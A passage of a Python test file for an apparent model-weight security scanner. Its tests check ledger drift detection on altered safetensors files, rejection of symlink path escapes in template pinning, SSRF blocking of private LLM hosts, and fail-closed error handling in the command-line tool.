    _make_clean_safetensors(shard1)
    (model_dir / "config.json").write_text(json.dumps({"model_type": "qwen3"}), encoding="utf-8")

    fp = ledger.fingerprint_target(model_dir, {})
    assert "model-00001-of-00002.safetensors" in fp["file_fingerprints"]

    ledger_path = tmp_path / "trust_ledger.json"
    ledger.save_ledger_entry(
        ledger_path,
        model_key="sharded_model",
        entry={"target_path": str(model_dir), "l1_status": "PASS", "fingerprint": fp},
    )
    assert ledger.verify_ledger_drift(ledger_path)["status"] == "PASS"

    # 1. Tamper sharded safetensors file in-place -> DRIFT_DETECTED
    payload2 = struct.pack("<4f", 9.0, 8.0, 7.0, 6.0)
    hdr2 = json.dumps(
        {"model.layers.0.mlp.gate_proj.weight": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, len(payload2)]}}
    ).encode("utf-8")
    shard1.write_bytes(struct.pack("<Q", len(hdr2)) + hdr2 + payload2)
    drift1 = ledger.verify_ledger_drift(ledger_path)
    assert drift1["status"] == "DRIFT_DETECTED"
    assert "file_fingerprints_changed" in drift1["results"][0]["diffs"]

    # Restore shard, re-record, then drop a benign custom .py file (PASS -> REVIEW regression)
    _make_clean_safetensors(shard1)
    fp_clean = ledger.fingerprint_target(model_dir, {})
    ledger.save_ledger_entry(
        ledger_path,
        model_key="sharded_model",
        entry={"target_path": str(model_dir), "l1_status": "PASS", "fingerprint": fp_clean},
    )
    (model_dir / "helper_custom.py").write_text("x = 1 + 1\n", encoding="utf-8")
    drift_py = ledger.verify_ledger_drift(ledger_path)
    assert drift_py["status"] == "DRIFT_DETECTED"
    diffs_py = drift_py["results"][0]["diffs"]
    assert "file_fingerprints_changed" in diffs_py
    assert "l1_status_regressed:PASS->REVIEW" in diffs_py

    # 2. Disambiguate two model dirs sharing the same basename ("8-bit")
    dir_a = tmp_path / "org_a" / "8-bit"
    dir_b = tmp_path / "org_b" / "8-bit"
    for d in (dir_a, dir_b):
        d.mkdir(parents=True)
        _make_clean_safetensors(d / "model.safetensors")

    disambig_ledger = tmp_path / "disambig_ledger.json"
    assert cli.main(["scan", str(dir_a), "--record-ledger", "--ledger", str(disambig_ledger), "--json"]) == 0
    key_a = json.loads(capsys.readouterr().out)["l5_trust_ledger"]["model_key"]
    assert cli.main(["scan", str(dir_b), "--record-ledger", "--ledger", str(disambig_ledger), "--json"]) == 0
    key_b = json.loads(capsys.readouterr().out)["l5_trust_ledger"]["model_key"]
    assert key_a != key_b
    loaded = ledger.load_ledger(disambig_ledger)
    assert set(loaded["models"].keys()) == {key_a, key_b}


def test_cli_d5_pin_disable_still_enforces_containment_and_missing_family(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    """D5-cli: WEIGHTSENTRY_PIN_DISABLE=1 must still reject symlink escapes and unknown families."""
    trusted_dir = tmp_path / "trusted"
    outside = tmp_path / "outside.jinja"
    outside.write_text("{{ messages }}", encoding="utf-8")

    cli.main(["pin", str(outside), "--family", "fam_x", "--trusted-dir", str(trusted_dir), "--writable", "--json"])
    capsys.readouterr()

    # Replace pinned file with escaping symlink
    pinned = trusted_dir / "fam_x.jinja"
    pinned.unlink()
    symlink_or_skip(pinned, outside)

    monkeypatch.setenv("WEIGHTSENTRY_PIN_DISABLE", "1")
    rc_escape = cli.main(
        ["verify-pin", "--family", "fam_x", "--resolve-llama-template", "--trusted-dir", str(trusted_dir), "--json"]
    )
    assert rc_escape == 2
    assert json.loads(capsys.readouterr().out)["error_code"] == "PIN_PATH_ESCAPE"

    # Unknown family must fail closed (never exit 0 with empty stdout)
    rc_missing = cli.main(
        ["verify-pin", "--family", "nonexistent", "--resolve-llama-template", "--trusted-dir", str(trusted_dir), "--json"]
    )
    assert rc_missing == 2
    assert json.loads(capsys.readouterr().out)["error_code"] == "UNKNOWN_FAMILY"


def test_cli_and_ledger_d15_fail_closed_invariants(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    """D15: Paired LLM flags, --disallow-private-llm-hosts, fail-closed remote default, GateError on bad ledger."""
    model_dir = tmp_path / "m_d15"
    model_dir.mkdir()
    _make_clean_safetensors(model_dir / "model.safetensors")
    (model_dir / "chat_template.jinja").write_text("{{ messages }}", encoding="utf-8")

    # 1. --llm-url without --llm-model -> exit 2 INCOMPLETE_LLM_CONFIG
    rc_url_only = cli.main(
        ["scan", str(model_dir), "--llm-url", "http://127.0.0.1:8080/v1/chat/completions", "--json"]
    )
    assert rc_url_only == 2
    assert json.loads(capsys.readouterr().out)["error_code"] == "INCOMPLETE_LLM_CONFIG"

    # 2. --llm-model without --llm-url -> exit 2 INCOMPLETE_LLM_CONFIG
    rc_model_only = cli.main(["scan", str(model_dir), "--llm-model", "auditor", "--json"])
    assert rc_model_only == 2
    assert json.loads(capsys.readouterr().out)["error_code"] == "INCOMPLETE_LLM_CONFIG"

    # 3. --disallow-private-llm-hosts blocks 127.0.0.1 -> exit 2 SSRF_BLOCKED
    rc_ssrf = cli.main(
        [
            "scan",
            str(model_dir),
            "--llm-url",
            "http://127.0.0.1:8080/v1/chat/completions",
            "--llm-model",
            "auditor",
            "--disallow-private-llm-hosts",
            "--json",
        ]
    )
    assert rc_ssrf == 2
    assert json.loads(capsys.readouterr().out)["error_code"] == "SSRF_BLOCKED"

    # 4. scan-remote omits status -> defaults fail-closed to BLOCKED (exit 2)
    monkeypatch.setattr(remote, "scan_hf_repo_ggufs", lambda repo_id, **_kw: {"repo_id": repo_id})
    rc_rem = cli.main(["scan-remote", "org/missing-status", "--json"])
    assert rc_rem == 2
    assert json.loads(capsys.readouterr().out)["overall_status"] == "BLOCKED"

    # 5. Directory passed as ledger path or invalid JSON -> GateError (not silent empty / INTERNAL_ERROR)
    dir_as_ledger = tmp_path / "ledger_is_dir"
    dir_as_ledger.mkdir()
    with pytest.raises(GateError) as exc_dir:
        ledger.load_ledger(dir_as_ledger)
    assert exc_dir.value.code == "LEDGER_NOT_A_FILE"

    bad_json_ledger = tmp_path / "bad_ledger.json"
    bad_json_ledger.write_text("{broken json", encoding="utf-8")
    rc_bad_led = cli.main(["verify-ledger", "--ledger", str(bad_json_ledger), "--json"])
    assert rc_bad_led == 2
    assert json.loads(capsys.readouterr().out)["error_code"] == "LEDGER_INVALID_JSON"
